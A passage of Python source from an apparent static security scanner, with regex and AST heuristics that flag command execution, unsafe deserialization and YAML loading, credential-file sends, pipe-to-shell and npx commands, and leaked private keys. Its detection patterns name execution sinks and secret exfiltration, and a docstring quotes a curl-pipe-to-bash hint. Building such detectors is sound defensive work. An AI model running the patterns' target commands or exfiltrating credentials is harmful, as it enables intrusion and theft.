    capability, the calls themselves must be classified. Group 1 is the function name."""
    # (Both alias forms name the module, so a file without it has no alias.)
    aliases = ({a for m in _JS_CP_ALIAS_RE.finditer(content) for a in m.groups() if a}
               if "child_process" in content else set())
    quals = [r"require\s*\(\s*" + _JS_CP_MODULE + r"\s*\)"]
    quals += [r"(?<![\w$.])" + re.escape(a) for a in sorted(aliases)]
    return re.compile(r"(?:" + "|".join(quals) + r")\s*\.\s*" + _JS_CP_FUNCS + r"\s*\(")


# Child-process function names that are also common local identifiers.
_JS_AMBIGUOUS_CP = frozenset({"exec", "spawn", "fork"})


def _js_defines_locally(content: str, name: str) -> bool:
    """Does this JS file bind ``name`` itself — ``function exec(``, ``const exec = (…)
    =>`` (not a ``require``/``import``), or a parameter ``function (exec)`` /
    ``(exec) =>``? Used only when the file never mentions child_process: then a bare
    ``exec(…)`` is that local function (wrap-ansi's line wrapper, a callback)."""
    if name not in content:  # every pattern below needs the name verbatim
        return False
    n = re.escape(name)
    if re.search(r"\bfunction\s*\*?\s*" + n + r"\s*\(", content):
        return True
    for m in re.finditer(r"\b(?:const|let|var)\s+" + n + r"\s*=([^;\n]{0,120})", content):
        if not re.search(r"\brequire\s*\(|\bimport\s*\(|\bprocess\b", m.group(1)):
            return True
    param = r"\(\s*(?:[^()]*?[,\s])?" + n + r"\s*(?:[,=)][^()]*)?\)"
    return bool(re.search(r"\bfunction\b[^(\n]{0,40}" + param + r"|" + param + r"\s*=>", content))
_PY_EVAL_CALL_RE = re.compile(r"(?<![.\w])(eval|exec)\s*\(")
_PY_DESER_CALL_RE = re.compile(
    r"\b(?:cPickle|_pickle|pickle|marshal|dill|jsonpickle)\.(loads?|decode)\s*\(",
)
_NP_LOAD_CTX_RE = re.compile(r"(?<![\w.])(?:np|numpy|\w+)\.load\s*\(|(?<![\w.])load\s*\(")
_RUAMEL_UNSAFE_RE = re.compile(r"""typ\s*=\s*\[?\s*['"]unsafe['"]""")


def _ruamel_safe_receiver(content: str, line: str) -> bool:
    """``x.load(...)`` where ``x`` is bound to ruamel.yaml's ``YAML()`` in this file
    (default typ='rt', a safe loader) and nothing in the file asks for typ='unsafe'."""
    m = re.search(r"\b(\w+)\.(?:unsafe_)?load(?:_all)?\s*\(", line)
    if not m or "unsafe_load" in line or _RUAMEL_UNSAFE_RE.search(content):
        return False
    recv = re.escape(m.group(1))
    return bool(re.search(r"\b" + recv + r"\s*=\s*(?:ruamel\.yaml\.)?YAML\s*\(", content))


WHY_RUAMEL_FACTORY = (
    "ruamel.yaml loader built with a safe loader type (round-trip or safe), which "
    "builds no arbitrary Python objects. Reported for visibility.")
# Code that makes a ruamel loader build arbitrary objects: an unsafe type, a
# constructor registered or swapped (on an instance or on a constructor class).
_RUAMEL_UNSAFE_ANY_RE = re.compile(
    r"""typ\s*=\s*\[?\s*['"](?:unsafe|full)['"]|\bunsafe_load\b|"""
    r"""\badd_(?:multi_)?constructor\b|\bUnsafe\w*(?:Constructor|Loader)\b|"""
    r"""\.\s*[Cc]onstructor\s*=(?!=)|"""
    r"""\bruamel\.yaml\.constructor\b|\b\w*Constructor\b\s*\.|\bregister_class\b""")


def _ruamel_factory_line(content: str, line: str) -> bool:
    """The yaml.load on ``line`` is a ruamel loader from a safe factory function
    (:func:`_ruamel_factory_receiver`), and nothing in this file registers or swaps a
    constructor or names an unsafe loader."""
    m = re.search(r"\b(\w+)\.load(?:_all)?\s*\(", line)
    if not m or "unsafe_load" in line or _RUAMEL_UNSAFE_ANY_RE.search(content):
        return False
    return _ruamel_factory_receiver(content, m.group(1))


def restore_vendor_key_sends(findings: list, texts: dict[str, str]) -> list:
    """A .env key send excused as its vendor's own authentication
    (``vendor_restore``: the disclosure, or the high of the 3-character form) becomes
    the critical credential-file send again when any file in view sets a ``*_proxy``
    environment variable (the request may go through someone else's proxy), or
    another Python file writes one of the module-level URL constants the host rested
    on (``mod.API_BASE = …``, ``setattr(mod, "API_BASE", …)``). Mutates and returns
    ``findings``."""
    marked = [f for f in findings if getattr(f, "vendor_restore", None) is not None]
    if not marked:
        return findings
    from src.scanner.loopback_pickle import _sets_proxy
    proxy = any(t and _sets_proxy(p, t) for p, t in texts.items())
    for f in marked:
        consts, _stem, payload = f.vendor_restore
        bad = proxy
        own = getattr(f, "file_path", "") or ""
        for p, t in texts.items():
            if bad:
                break
            if not t or p == own or not p.lower().endswith((".py", ".pyi")):
                continue
            for n in consts:
                ne = re.escape(n)
                if re.search(r"\.\s*" + ne + r"\s*=(?!=)", t) or (
                        re.search(r"""['"]""" + ne + r"""['"]""", t)
                        and re.search(r"\bsetattr\s*\(|__dict__|\bvars\s*\(", t)):
                    bad = True
                    break
        if bad:
            f.name, f.severity, f.kind, f.capability = (
                _CREDENTIAL_EXFIL_NAME, "critical", "defect", "")
            f.payload, f.remediation = payload, ""
    return findings


def restore_ruamel_factory(findings: list, texts: dict[str, str]) -> list:
    """Give a ruamel factory load (``ruamel_pre``) its grade back when any Python file
    in view registers or swaps a ruamel constructor (``RoundTripConstructor.
    add_multi_constructor(…)`` at class level makes every round-trip loader unsafe) or
    names an unsafe loader. Mutates and returns ``findings``."""
    lowered = [f for f in findings if getattr(f, "ruamel_pre", None) is not None
               and f.severity == "low" and f.remediation == WHY_RUAMEL_FACTORY]
    if not lowered:
        return findings
    if any(p.lower().endswith((".py", ".pyi")) and t and _RUAMEL_UNSAFE_ANY_RE.search(t)
           for p, t in texts.items()):
        for f in lowered:
            f.severity, f.payload = f.ruamel_pre
            f.remediation = ""
    return findings


# ruamel.yaml loader types that build no arbitrary Python objects: the default
# round-trip loader (``typ=None`` / ``"rt"``), ``"safe"`` and ``"base"``.
_RUAMEL_SAFE_TYPS = frozenset({None, "rt", "safe", "base"})
_RUAMEL_IMPORT_RE = re.compile(
    r"^\s*from\s+ruamel\.yaml\s+import\s+[^\n]*\bYAML\b(?!\s+as\b)", re.MULTILINE)


def _ruamel_factory_receiver(content: str, recv: str) -> bool:
    """``recv.load(...)`` where every binding of ``recv`` in the file is a call to a
    module-level function of this file that only returns a ruamel ``YAML(typ=…)`` with
    a safe loader type (serena's ``yaml = _create_yaml(...)``, whose ``typ`` is ``None``
    or ``"safe"``). Strict: ``YAML`` imported from ruamel.yaml under its own name,
    ``recv`` never a module import, every ``typ`` a literal (or a local bound only to
    literals) from :data:`_RUAMEL_SAFE_TYPS`, and nothing in the file replaces a
    loader's constructor or type (``y.Constructor = …``, ``y.typ = …``)."""
    import ast
    if not _RUAMEL_IMPORT_RE.search(content):
        return False
    try:
        tree = ast.parse(content)
    except (SyntaxError, ValueError, RecursionError):
        return False
    funcs = {n.name: n for n in tree.body if isinstance(n, ast.FunctionDef)}
    binds: list[ast.AST] = []
    for node in ast.walk(tree):
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            if any((a.asname or a.name.split(".")[0]) == recv for a in node.names):
                return False
            if any((a.asname or a.name) == "YAML" for a in node.names) and not (
                    isinstance(node, ast.ImportFrom) and node.module == "ruamel.yaml"):
                return False  # another module's YAML
        if (isinstance(node, ast.Name) and node.id == "YAML"
                and not isinstance(node.ctx, ast.Load)) or (
                isinstance(node, (ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef))
                and node.name == "YAML"):
            return False  # YAML rebound in this file
        if isinstance(node, ast.Attribute) and isinstance(node.ctx, ast.Store) and \
                node.attr in ("Constructor", "constructor", "typ", "Loader"):
            return False
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda)):
            args = node.args
            if any(a.arg == recv for a in [*args.posonlyargs, *args.args,
                                           *args.kwonlyargs, args.vararg, args.kwarg] if a):
                return False
        if isinstance(node, ast.Name) and node.id == recv and \
                isinstance(node.ctx, (ast.Store, ast.Del)):
            binds.append(node)
    if not binds:
        return False

    def safe_typ(value: ast.AST, scope: ast.AST) -> bool:
        if isinstance(value, ast.Constant):
            return value.value in _RUAMEL_SAFE_TYPS
        if isinstance(value, (ast.List, ast.Tuple)):
            return bool(value.elts) and all(safe_typ(e, scope) for e in value.elts)
        if isinstance(value, ast.IfExp):
            return safe_typ(value.body, scope) and safe_typ(value.orelse, scope)
        if isinstance(value, ast.Name):
            sets = [n for n in ast.walk(scope) if isinstance(n, ast.Name)
                    and n.id == value.id and not isinstance(n.ctx, ast.Load)]
            vals = [a.value for a in ast.walk(scope) if isinstance(a, ast.Assign)
                    and any(isinstance(t, ast.Name) and t.id == value.id for t in a.targets)]
            return bool(vals) and len(vals) == len(sets) and all(
                safe_typ(v, scope) for v in vals)
        return False

    def safe_yaml_call(value: ast.AST, scope: ast.AST) -> bool:
        if not isinstance(value, ast.Call) or value.args:
            return False
        f = value.func
        if not (isinstance(f, ast.Name) and f.id == "YAML"):
            return False
        for kw in value.keywords:
            if kw.arg is None:
                return False  # **kwargs
            if kw.arg == "typ" and not safe_typ(kw.value, scope):
                return False
        return True

    def safe_factory(fn: ast.FunctionDef) -> bool:
        rets = [n for n in ast.walk(fn) if isinstance(n, ast.Return)]
        if not rets:
            return False
        for r in rets:
            v = r.value
            if v is None:
                return False
            if safe_yaml_call(v, fn):
                continue
            if not isinstance(v, ast.Name):
                return False
            sets = [n for n in ast.walk(fn) if isinstance(n, ast.Name)
                    and n.id == v.id and not isinstance(n.ctx, ast.Load)]
            vals = [a.value for a in ast.walk(fn) if isinstance(a, ast.Assign)
                    and len(a.targets) == 1 and isinstance(a.targets[0], ast.Name)
                    and a.targets[0].id == v.id]
            if not vals or len(vals) != len(sets) or not all(
                    safe_yaml_call(x, fn) for x in vals):
                return False
        return True

    assigns = [a for a in ast.walk(tree) if isinstance(a, ast.Assign)
               and len(a.targets) == 1 and isinstance(a.targets[0], ast.Name)
               and a.targets[0].id == recv]
    if len(assigns) != len(binds):
        return False  # a for / with / walrus / tuple binding, or a del
    for a in assigns:
        v = a.value
        if not (isinstance(v, ast.Call) and isinstance(v.func, ast.Name)
                and v.func.id in funcs and safe_factory(funcs[v.func.id])):
            return False
    return True


def _yaml_receiver_not_pyyaml(content: str, line: str) -> bool:
    """``YAML.load(...)`` (any receiver spelled other than the module's own ``yaml``)
    where this file binds that name to its own class: ``class YAML`` or ``from <a
    module other than yaml> import ... YAML``. The rule ignores case so an alias
    (``import yaml as YAML``) still fires; Ultralytics' own minimal ``YAML`` reader read
    as PyYAML 13 times (2026-11-10). Any binding of the name to PyYAML (``import yaml
    as YAML``, ``YAML = yaml``, ``from yaml import ...``) keeps the finding."""
    m = re.search(r"\b(\w+)\.(?:unsafe_)?load(?:_all)?\s*\(", line)
    if not m or m.group(1) == "yaml" or m.group(1).lower() != "yaml":
        return False
    recv = re.escape(m.group(1))
    if re.search(r"\bimport\s+(?:[\w.]+\s+as\s+\w+\s*,\s*)*[\w.]*yaml\w*\s+as\s+" + recv
                 + r"\b|\b" + recv + r"\s*=\s*[\w.]*yaml\b|\bfrom\s+[\w.]*yaml\s+import\b",
                 content):
        return False
    own = (r"^\s*class\s+" + recv + r"\b"
           r"|^\s*from\s+(?![\w.]*yaml\b)[\w.]+\s+import\s*\(?[^()\n]*\b" + recv
           + r"\b(?!\s+as\b)"
           r"|^\s*from\s+(?![\w.]*yaml\b)[\w.]+\s+import\s*\([^()]*\b" + recv
           + r"\b(?!\s+as\b)[^()]*\)")
    return bool(re.search(own, content, re.MULTILINE))


_FS_RW_RULES = frozenset({
    "Unrestricted file read (Python)", "Unrestricted file write (Python)",
    "fs.readFileSync / writeFileSync (Node.js)",
})
_RMTREE_CALL_RE = re.compile(r"(shutil\.rmtree|fs\.rm(?:Sync)?|rimraf(?:\.sync)?)\s*\(")
_DEF_EVAL_EXEC_RE = re.compile(r"(?:async\s+)?def\s+(?:eval|exec)\s*\(")
_PY_ASSIGN_RE_CACHE: dict[str, re.Pattern[str]] = {}
_UNTRUSTED_WINDOW = 45   # lines: "untrusted input nearby" for the dynamic-argv rules
_HEX_SINK_WINDOW = 3     # lines: an exec/decode sink this close makes a hex blob execution
_HEX_SINK_RE = re.compile(
    r"\b(?:exec|eval|Function|fromhex|unhexlify|b64decode|decompress|compile)\s*\(|vm\.run",
)
_HEX_SKIP_LANGS = frozenset({"rust", "go", "java"})
_HEX_SINK_CHARS = 400    # ... and within this many characters of the hex run
_DECODED_EXEC_LINE_RE = next(
    p for n, p, _s in OBFUSCATION_PATTERNS if n == "Decoded payload fed to exec/eval"
)


def _python_prose_lines(content: str) -> set[int]:
    """0-based indices of lines that are INSIDE a multi-line string (docstrings, help
    text) in a Python file, plus the opening line when it begins with the quote. Code
    pattern groups skip these; secrets / injection / unicode still scan prose. Uses
    ``tokenize``; falls back to a triple-quote toggle scan on tokenize errors."""
    import io
    import tokenize

    prose: set[int] = set()
    try:
        for tok in tokenize.generate_tokens(io.StringIO(content).readline):
            if tok.type != tokenize.STRING:
                continue
            (srow, scol), (erow, ecol) = tok.start, tok.end
            opens_line = tok.line[:scol].strip() == ""
            if erow == srow:
                # A one-line docstring / bare string statement is prose too.
                if opens_line and tok.line[ecol:].strip() in ("", ")", ","):
                    prose.add(srow - 1)
                continue
            start = srow - 1 if opens_line else srow
            prose.update(range(start, erow))  # closing line keeps its code tail
        return prose
    except (tokenize.TokenError, SyntaxError, IndentationError, ValueError):
        pass
    prose = set()
    in_str: str | None = None
    for i, line in enumerate(content.split("\n")):
        if in_str is not None:
            prose.add(i)
            if in_str in line:
                in_str = None
            continue
        stripped = line.strip()
        for q in ('"""', "'''"):
            first = line.find(q)
            if first == -1:
                continue
            if line.count(q) % 2 == 1:
                in_str = q
                if stripped.startswith(q):
                    prose.add(i)
            break
    return prose


def _js_prose_lines(content: str) -> set[int]:
    return _js_string_state(content)[0]


def _js_string_state(content: str) -> tuple[set[int], set[int]]:
    """``(prose, continuation)`` for a JS/TS file, both 0-based line sets:

    * ``prose`` — lines strictly INSIDE a multi-line template literal or block comment
      (README-style text that bundles embed: install instructions with
      `curl … | bash`, `npx …` hints);
    * ``continuation`` — lines that BEGIN inside a template literal (prose lines plus
      the closing line, whose code tail is still scanned) so a per-line string check
      can start in the right state.

    Nested ``${…}`` expressions are tracked so code inside them is not prose.
    Conservative: on any confusion the walk simply ends and later lines are code."""
    prose: set[int] = set()
    continuation: set[int] = set()
    i, n, line = 0, len(content), 0
    # state stack: "tpl" (inside backtick), "expr" (inside ${…} of a template, brace depth)
    stack: list[list] = []
    in_str: str | None = None
    in_block_comment = False
    escape = False
    while i < n:
        ch = content[i]
        if ch == "\n":
            if in_block_comment or (stack and stack[-1][0] == "tpl"):
                prose.add(line + 1)
                continuation.add(line + 1)
            if in_str in ("'", '"'):
                in_str = None
            line += 1
            i += 1
            escape = False
            continue
        if in_block_comment:
            if content.startswith("*/", i):
                in_block_comment = False
                prose.discard(line)
                i += 2
                continue
            i += 1
            continue
        if in_str is not None:
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == in_str:
                in_str = None
            i += 1
            continue
        if stack and stack[-1][0] == "tpl":
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == "`":
                stack.pop()
                prose.discard(line)  # closing line keeps its code tail
            elif content.startswith("${", i):
                stack.append(["expr", 0])
                prose.discard(line)  # this line carries code inside the template
                i += 2
                continue
            i += 1
            continue
        # code (top level or inside a ${…} expression)
        if content.startswith("//", i):
            i = content.find("\n", i)
            if i == -1:
                break
            continue
        if content.startswith("/*", i):
            in_block_comment = True
            i += 2
            continue
        if ch == "/":
            # A regex literal (`/don't/`) would desync the quote state; skip it when the
            # previous significant char says an operand is expected here.
            j = i - 1
            while j >= 0 and content[j] in " \t":
                j -= 1
            prev = content[j] if j >= 0 else "\n"
            if prev in "(,=:[!&|?{};+-*%<>~^\n" or content[max(0, j - 5): j + 1].endswith(
                    ("return", "typeof")):
                k = i + 1
                in_class = False
                while k < n and content[k] != "\n":
                    c2 = content[k]
                    if c2 == "\\":
                        k += 2
                        continue
                    if in_class:
                        if c2 == "]":
                            in_class = False
                    elif c2 == "[":
                        in_class = True
                    elif c2 == "/":
                        break
                    k += 1
                if k < n and content[k] == "/":
                    i = k + 1
                    continue
        if ch in "'\"":
            in_str = ch
        elif ch == "`":
            stack.append(["tpl", line])
        elif stack and stack[-1][0] == "expr":
            if ch == "{":
                stack[-1][1] += 1
            elif ch == "}":
                if stack[-1][1] == 0:
                    stack.pop()
                else:
                    stack[-1][1] -= 1
        i += 1
    return prose, continuation


def _in_prose_string_at(line: str, pos: int, start_in: str | None = None) -> bool:
    r"""True if ``line[pos]`` sits inside a quoted string literal on that line AND the
    string reads as prose up to that point (>= 3 words precede the match inside it):
    `'Run \`npx foo\` to retry'` in an error message is advice to a human;
    `run("npx foo")` / `URL = 'https://…'` are code. ``start_in`` seeds the state for
    a line that begins inside a template literal opened on an earlier line."""
    in_str: str | None = start_in
    escape = False
    str_start = 0
    for i, ch in enumerate(line[:pos]):
        if in_str is not None:
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == in_str:
                in_str = None
        elif ch in "'\"`":
            in_str = ch
            str_start = i + 1
    if in_str is None:
        return False
    return len(line[str_start:pos].split()) >= 3


def _in_string_literal_at(line: str, pos: int) -> bool:
    """True if ``line[pos]`` sits inside a quoted string literal opened on that line."""
    in_str: str | None = None
    escape = False
    for ch in line[:pos]:
        if in_str is not None:
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == in_str:
                in_str = None
        elif ch in "'\"`":
            in_str = ch
    return in_str is not None


# Shell-script payload files run their text as commands; a `curl … | sh` there is code.
_SHELL_PAYLOAD_EXTS = frozenset({".sh", ".bash", ".zsh", ".ps1", ".bat", ".cmd", ".vbs"})
# Anything in a file that can run a command string or hand it to code that does
# (including indirect lookups), checked before treating a pipe-to-shell STRING in a
# shipped test file as an executed payload.
_FILE_EXEC_SINK_RE = re.compile(
    r"\bsubprocess\b|\bos\.(?:system|popen|exec\w*|spawn\w*)\b|\bPopen\b|\bpty\.spawn\b|"
    r"\bcommands\.getoutput\b|\bshlex\b|\bexec\s*\(|\beval\s*\(|\bcompile\s*\(|"
    r"__import__|\bimportlib\b|\bgetattr\s*\(|\bchild_process\b|\bexec(?:Sync|File\w*)?\s*\(|"
    r"\bspawn(?:Sync)?\s*\(|\bFunction\s*\(|\bvm\.\w+|\brequire\s*\(\s*[^'\"]|\bimport\s*\(|"
    r"\bsh\s*\(|\$\s*`|\bzx\b|\bexeca\b|\bshelljs\b",
)


# npm runs only these package.json scripts on a consumer's machine (`npm install` of the
# package as a dependency); everything else under "scripts" is the maintainer's.
_NPM_CONSUMER_SCRIPTS = frozenset({
    "preinstall", "install", "postinstall", "prepare", "preprepare", "postprepare",
})
_PKG_JSON_SCRIPT_RE = re.compile(r'^\s*"([^"]+)"\s*:\s*"')
_HELP_PRINT_RE = re.compile(
    r"\b(?:console\.(?:log|error|warn|info)|print|echo|usage|USAGE|help|HELP)\b|"
    r"process\.std(?:out|err)\.write|sys\.std(?:out|err)\.write")


# A call that runs its string argument as a process (JS child_process / execa / zx,
# Python subprocess / os). Used to tell a printed `npx` hint from one that is spawned.
_RUN_CALL_RE = re.compile(
    r"(?<![\w$])(?:exec|execSync|execFile|execFileSync|spawn|spawnSync|fork|execa|execaSync"
    r"|execaCommand|execaCommandSync|execCommand|system|popen|Popen|run|call|check_call"
    r"|check_output|getoutput|getstatusoutput|shell|sh)\s*\(|(?<![\w$])\$\s*`")
_BOUND_NAME_RE = re.compile(r"([A-Za-z_$][\w$]*)\s*(?::\s*[\w$<>\[\]|. ]+)?=(?![=>])[^=]*$")


def _runs_call(text: str, extra_run: tuple = ()) -> bool:
    """A run call in ``text``: a known runner name, or a call through a name this file
    binds to one (``src/scanner/exec_alias.py``)."""
    return bool(_RUN_CALL_RE.search(text)) or any(r.search(text) for r in extra_run)


def _npx_string_runs(lines: list[str], idx: int, line: str, pos: int, str_start: int,
                     start_in: str | None, extra_run: tuple = ()) -> bool:
    """Is the string holding this `npx …` spawned rather than printed? It is the
    argument of a run call on this line (`console.log(execSync('npx foo'))`), or it is
    bound to a name that a run call in the file uses (`const USAGE = 'npx foo'` …
    `execSync(USAGE)`). Adversarial recall review of the help-text relaxation (#24).
    ``extra_run``: alias-call regexes for this file."""
    if _runs_call(line[:pos], extra_run):
        return True
    name = None
    if start_in is None:
        m = _BOUND_NAME_RE.search(line[:max(0, str_start - 1)])
        name = m.group(1) if m else None
    else:
        # A template literal opened on an earlier line: the binding is where it opened.
        for n in range(idx - 1, max(-1, idx - 60), -1):
            tick = lines[n].find("`")
            if tick == -1:
                continue
            if _runs_call(lines[n][:tick + 1], extra_run):
                return True
            m = _BOUND_NAME_RE.search(lines[n][:tick])
            name = m.group(1) if m else None
            break
    if not name or name in ("const", "let", "var"):
        return False
    return any(n != idx and _runs_call(ln, extra_run) and _uses_name(ln, name)
               for n, ln in enumerate(lines))


def _maintainer_script_owners(content: str, memo: list, idx: int, line: str,
                              pattern: re.Pattern[str]) -> set[str] | None:
    """The package.json scripts holding EVERY match of ``pattern`` on line ``idx``
    when none of them is reachable from an install lifecycle script; ``None`` when a
    match is outside ``scripts``, in a reachable script, or the file is unparseable."""
    if not memo:
        memo.append(npm_scripts.parse_scripts(content))
    info = memo[0]
    if info is None:
        return None
    return npm_scripts.maintainer_scripts_at(
        info, idx, [(m.start(), m.end()) for m in pattern.finditer(line)])


def _npx_not_a_load(file_path: str, line: str, pos: int, start_in: str | None = None,
                    lines: list[str] | None = None, idx: int = 0,
                    extra_run: tuple = ()) -> bool:
    """An `npx <pkg>` that never runs for a consumer (precision PR 2): a maintainer script
    in package.json (not an install lifecycle hook), or help text a CLI prints, i.e.
    the match sits in a string literal that is indented help (`'  npx foo\\n'`), carries
    a `\\n` escape, or is on a print/usage line, and the string is not itself spawned
    (``_npx_string_runs``)."""
    if Path(file_path).name.lower() == "package.json":
        m = _PKG_JSON_SCRIPT_RE.match(line)
        return bool(m and m.group(1) not in _NPM_CONSUMER_SCRIPTS and m.end() <= pos)
    in_str: str | None = start_in
    escape = False
    str_start = 0
    for i, ch in enumerate(line[:pos]):
        if in_str is not None:
            if escape:
                escape = False
            elif ch == "\\":
                escape = True
            elif ch == in_str:
                in_str = None
        elif ch in "'\"`":
            in_str = ch
            str_start = i + 1
    if in_str is None:
        return False
    if _npx_string_runs(lines if lines is not None else [line],
                        idx if lines is not None else 0, line, pos, str_start, start_in,
                        extra_run):
        return False
    before = line[str_start:pos]
    if before.startswith("  ") and not before.strip():
        return True
    tail = line[str_start:]
    return "\\n" in tail or bool(_HELP_PRINT_RE.search(line))


_DOC_PROSE_EXTS = frozenset({".md", ".markdown", ".mdx", ".rst", ".txt", ".adoc"})
_NPX_DOC_WHY = ("Command shown in documentation; nothing in this file runs it. Reported "
                "for visibility.")


def _npx_doc_prose_file(file_path: str) -> bool:
    """Documentation a person reads (README, docs/*.md, CHANGELOG …), where an `npx foo`
    is a command shown to a human. An agent instruction file (SKILL.md, AGENTS.md,
    CLAUDE.md, llms.txt, anything under skills/ / .claude/ / prompts/ …) tells an agent
    to RUN it, so it is not documentation here (npx policy, 2026-10-19)."""
    from src.scanner.package_context import AGENT_INSTRUCTION_DIRS, AGENT_INSTRUCTION_NAMES
    p = Path(file_path.lower())
    if p.suffix not in _DOC_PROSE_EXTS or p.name in AGENT_INSTRUCTION_NAMES:
        return False
    return not any(part in AGENT_INSTRUCTION_DIRS for part in p.parts[:-1])


# One PEM body line once its quoting is peeled off: optional leading ``+``/``,``/``(``
# (a key assembled from parts), an optional string prefix and quote, the base64 run, an
# optional ``\n`` escape, closing quote and trailing ``,;+)]\``. The WHOLE line must be
# that, so an identifier inside code (``elasticsearchConnectivityCheckPathPlaceholder:
# "…"`` in an i18n table) never counts as key material.
_PEM_BODY_LINE_RE = re.compile(
    r"""^[\s+,(\[]*(?:[bBrRuU]{0,2}["'`])?([A-Za-z0-9+/]{40,}={0,2})"""
    r"""(?:\\[rn])*["'`]?[\s,;+)\]\\]*$""")


def _pem_body_token(token: str) -> bool:
    """A base64 run shaped like a key line: >= 2 digits. A real 64-char key line holds
    ~10 digits (no digit at all is ~2e-5 likely); a camelCase identifier holds none."""
    return sum(ch.isdigit() for ch in token) >= 2


def _pem_body_line(text: str) -> bool:
    m = _PEM_BODY_LINE_RE.match(text)
    return bool(m and _pem_body_token(m.group(1)))


def _pem_tail_has_body(tail: str) -> bool:
    """A body on the marker's own line, after ``\n`` escapes (a one-line JSON / string
    literal key): any escape-separated segment is a whole base64 key line."""
    for seg in re.split(r"\\[rn]|\s+", tail):
        seg = seg.strip("\"'`,;+)]")
        if PEM_BODY_RE.fullmatch(seg) and _pem_body_token(seg):
            return True
    return False


def _pem_has_body(lines: list[str], idx: int, marker_end: int) -> bool:
    """True when a real key body follows the PEM header at ``lines[idx]``: a base64 key
    line on the same line (after a ``\n`` escape), within the next 2 lines, or >= 3 such
    lines anywhere near a marker (a key assembled from parts). A body line is the whole
    line (quotes/commas peeled off) in the base64 charset with digits, so prose and
    identifiers near a bare marker (a UI placeholder string) never count."""
    if _pem_tail_has_body(lines[idx][marker_end:]):
        return True
    for n in range(idx + 1, min(len(lines), idx + 3)):
        if _pem_body_line(lines[n]):
            return True
    lo, hi = max(0, idx - 30), min(len(lines), idx + 60)
    body_lines = sum(1 for n in range(lo, hi) if _pem_body_line(lines[n]))
    return body_lines >= 3


_EC_PUBKEY_OID_DER = bytes.fromhex("2a8648ce3d0201")  # id-ecPublicKey
_EC_PRIV_HDR = b"\x02\x01\x01\x04"  # ECPrivateKey: version 1, then the scalar OCTET STRING
_PEM_LINE_RE = re.compile(r"[A-Za-z0-9+/]+={0,2}")
WHY_TRIVIAL_KEY = ("An EC private key whose secret scalar is a tiny number (under 2^32), "
                   "so anyone can derive it: a placeholder or deliberately public test "
                   "key, not a leaked secret. Reported for visibility.")


def _pem_trivial_ec_key(lines: list[str], idx: int) -> bool:
    """True when the PEM block opening at ``lines[idx]`` is a well-formed, unencrypted EC
    private key (SEC1 or PKCS#8) whose private scalar is below 2^32, e.g. the
    d=4 key of a known-compromised CA shipped as test data. A random key's scalar never is.
    Anything that does not parse exactly (RSA, extra bytes, two keys) returns False."""
    import base64

    head = lines[idx]
    if "ENCRYPTED" in head:
        return False
    body: list[str] = []
    for ln in lines[idx + 1: idx + 40]:
        s = ln.strip().strip("\"',")
        if s.startswith("-----END"):
            break
        if not _PEM_LINE_RE.fullmatch(s):
            return False
        body.append(s)
    else:
        return False
    try:
        der = base64.b64decode("".join(body), validate=True)
    except ValueError:
        return False
    if not 8 < len(der) <= 400 or der[0] != 0x30:
        return False
    if der[1] < 0x80:
        hdr, total = 2, der[1]
    elif der[1] == 0x81:
        hdr, total = 3, der[2]
    elif der[1] == 0x82:
        hdr, total = 4, int.from_bytes(der[2:4], "big")
    else:
        return False
    if hdr + total != len(der):
        return False
    if "EC PRIVATE KEY" not in head and _EC_PUBKEY_OID_DER not in der:
        return False
    pos = der.find(_EC_PRIV_HDR)
    if pos < 0 or der.find(_EC_PRIV_HDR, pos + 1) >= 0:
        return False
    n = der[pos + 4] if pos + 4 < len(der) else 0
    scalar = der[pos + 5: pos + 5 + n]
    if not 20 <= n <= 72 or len(scalar) != n:
        return False
    if int.from_bytes(scalar, "big") >= 2 ** 32:
        return False
    # The whole block must be exactly the key the tiny scalar defines: re-encoding it
    # gives the same bytes, so no other field (a `publicKey` bit string, `parameters`)
    # can carry a real secret next to the placeholder scalar.
    try:
        from cryptography.hazmat.primitives import serialization as _ser
        from cryptography.hazmat.primitives.asymmetric import ec as _ec

        key = _ser.load_der_private_key(der, password=None)
        if not isinstance(key, _ec.EllipticCurvePrivateKey):
            return False
        if key.private_numbers().private_value != int.from_bytes(scalar, "big"):
            return False
        fmt = (_ser.PrivateFormat.TraditionalOpenSSL if "EC PRIVATE KEY" in head
               else _ser.PrivateFormat.PKCS8)
        return key.private_bytes(_ser.Encoding.DER, fmt, _ser.NoEncryption()) == der
    except Exception:  # noqa: BLE001 - anything that does not round-trip stays critical
        return False


# Code that uses a key to authenticate to a live service: an HTTP / RPC client, a JWT
# signer, an Authorization header. A trivial key used that way is a credential the
# service accepts, so it keeps its grade.
_KEY_USED_LIVE_RE = re.compile(
    r"""\b(?:requests|httpx|aiohttp|urllib3|niquests)\s*\.\s*(?:get|post|put|patch|delete|"""
    r"""request|head|Session|Client|AsyncClient|ClientSession|PoolManager)\b"""
    r"""|\burllib\.request\b|\burlopen\s*\(|\bhttp\.client\b|\bHTTPSConnection\b"""
    r"""|\b(?:undici|axios|got|ky|superagent|grpc|boto3|paramiko|asyncssh|smtplib|ftplib)\b"""
    r"""|\bfetch\s*\(|\bjwt\s*\.\s*(?:encode|sign)\b|\bjose\b|\bjsonwebtoken\b"""
    r"""|['"]Authorization['"]|\bAuthorization\s*[:=]|\bBearer\s|\bcreate_connection\s*\(""")
# Code files only: a RECORD / docs file naming the key file uses nothing.
_KEY_USER_EXTS = frozenset({
    ".py", ".pyw", ".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx", ".rb",
    ".go", ".rs", ".php", ".java", ".kt", ".cs", ".sh", ".bash", ".ps1", ".lua", ".pl"})


def _pem_holder_name(lines: list[str], idx: int) -> str:
    """The name a PEM block opening at ``lines[idx]`` is assigned to (``K = \"\"\"`` on
    that line or the one above), else ''."""
    for ln in (lines[idx], lines[idx - 1] if idx else ""):
        m = re.match(r"\s*(?:(?:export\s+)?(?:const|let|var)\s+)?([A-Za-z_$][\w$]*)\s*(?::[^=]+)?=",
                     ln)
        if m:
            return m.group(1)
    return ""


def restore_trivial_keys(findings: list, texts: dict[str, str]) -> list:
    """A trivial EC key lowered per file (``trivial_key_pre``) gets its grade back when
    another code file in view names its holder or its file and uses a key against a
